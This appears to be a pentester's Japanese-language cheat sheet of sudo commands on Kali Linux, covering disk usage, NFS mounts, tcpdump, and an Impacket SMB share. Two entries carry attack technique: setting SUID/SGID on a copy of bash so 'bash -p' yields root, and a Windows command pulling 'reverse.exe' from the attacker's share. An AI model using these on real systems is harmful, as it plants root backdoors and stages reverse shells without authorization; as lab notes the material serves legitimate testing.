# sudoで実行できるファイル一覧

## Message

``sudo -l`` で現在のユーザーが ``sudo`` 経由で実行可能なコマンド一覧を表示する。  

## Command

```bash batch
sudo -l
```

## Result

```bash stdout
既定値のエントリと照合中 (ユーザー名 hoge) (ホスト名 kali):
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

ユーザー hoge は kali 上で コマンドを実行できます
    (ALL : ALL) ALL
```

## Tag

{none}

# 1階層指定でディスク使用量の確認

## Message

``du`` でディスク使用量を確認する。  
``-h`` で人間可読形式、``-d 1`` で1階層のみ表示する。  
特定ディレクトリ直下の容量調査に便利。

## Command

```bash batch
sudo du -h -d 1 /opt
```

## Result

```bash stdout
876M	/opt/BurpSuitePro
12M	/opt/mdcat-2.7.1-x86_64-unknown-linux-gnu
60M	/opt/nvim-linux-x86_64
12K	/opt/containerd
947M	/opt
```

## Tag

du,デスク,使用量

# NFS: マウント

## Message

``mount`` を使用してNFS共有をマウントする。  
``-t nfs`` でタイプ指定、``-o vers=3,nolock`` でNFSバージョンやロック動作を調整する。  
サーバー設定によって ``vers=2/3/4`` や ``nolock`` の有無を変更する必要がある。

## Command

```bash batch
sudo mount -t nfs -o vers=3,nolock 10.49.164.155:/tmp ./mount
```

## Result

```bash stdout

```

## Tag

nfs

# SUID: setuidの付与

## Message

``chmod u+s`` でSUIDビットを付与する。  
実行時にファイル所有者の権限で動作するようになる。  
権限昇格検証やSUID悪用検証で使用する。
``bash`` に、``suid`` をつけると、 ``bash -p`` でroot権限で実行できる。

## Command

```bash batch
sudo chmod u+s ./bash
```

## Result

```bash stdout

```

## Tag

bash,sudi,priv

# SGID: setgidの付与

## Message

``chmod g+s`` でSGIDビットを付与する。  
実行時にファイルのグループ権限で動作する。
``bash`` に、``sgid`` をつけると、 ``bash -p`` でroot権限で実行できる。

## Command

```bash batch
sudo chmod g+s ./bash
```

## Result

```bash stdout

```

## Tag

bash,sgid,priv

# ルート(/)配下のディスク使用量の確認

## Message

``du`` と ``sort`` を組み合わせてルート直下のディスク使用量を確認する。  
``-x`` で同一ファイルシステムのみ、``--max-depth=1`` で1階層表示。  
容量の大きいディレクトリを特定する際に使用する。

## Command

```bash batch
sudo du -xh / --max-depth=1 | sort -h
```

## Result

```bash stdout
6.9M	/etc
230M	/tmp
947M	/opt
3.0G	/home
2.0M	/boot
16G	/var
4.0K	/media
9.9G	/usr
8.0K	/mnt
140K	/root
16K	/lost+found
4.0K	/srv
30G	/
```

## Tag
# カレントディレクトリをSMB共有として公開

## Message

- `kali` : windowsから見える共有名。1
- `.` : 共有するパス。この場合はカレントディレクトリ。

windowsからは以下のコマンドで、ファイルの取得が可能。

```ps1
copy \\10.10.10.10\kali\reverse.exe C:\Temp/reverse.exe
```

## Command

```bash pty
sudo -S python3 /usr/share/doc/python3-impacket/examples/smbserver.py kali .
```

## Result

```bash stdout
[sudo] password for banister: 
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Callback added for UUID 4B324FC8-1670-01D3-1278-5A47BF6EE188 V:3.0
[*] Callback added for UUID 6BFFD098-A112-3610-9833-46C3F87E345A V:1.0
^C
Interrupted, exiting...

```

## Tag

samba,SMB,共有
# ポート指定

## Message

80番を指定。`port 80` の代わりに、`icmp` 等もできる

## Command

```bash batch
sudo tcpdump -i tun0 port 80
```

## Result

```bash stdout

```

## Tag

tcpdump,ポート
